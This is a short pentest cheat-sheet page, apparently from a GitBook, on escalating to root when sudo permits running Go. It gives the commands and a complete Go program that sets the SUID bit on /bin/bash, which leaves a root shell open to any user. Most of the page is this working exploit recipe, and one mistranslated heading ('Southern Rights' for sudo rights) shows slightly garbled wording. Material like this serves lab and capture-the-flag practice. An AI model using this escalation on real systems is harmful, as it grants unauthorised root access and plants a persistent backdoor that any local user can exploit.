---
icon: terminal
---

# Sudo (Go) - Linux Privilege Escalation

**Search for Southern Rights:**

```bash
sudo -l
```

Ability to run Go as root:

<figure><img src="../../.gitbook/assets/image (1755).png" alt=""><figcaption></figcaption></figure>

**Create root.go file:**

* Move to the system directory `/tmp` and create a `root.go` file with the following content code:

```go
package main

import (
    "log"
    "os/exec"
)

func main() {
	cmd := exec.Command("chmod", "u+s", "/bin/bash")

	err := cmd.Run()
	
	if err != nil {
		log.Fatal(err)
	}
}
```

** Implementation of root.go file with Go:**

* Using Go to run the `root.go` file, which changes the permissions of `/bin/bash` to allow any user to run it with root user privileges.

```bash
sudo /usr/local/go/bin/go run root.go
```

<figure><img src="../../.gitbook/assets/image (1756).png" alt=""><figcaption></figcaption></figure>
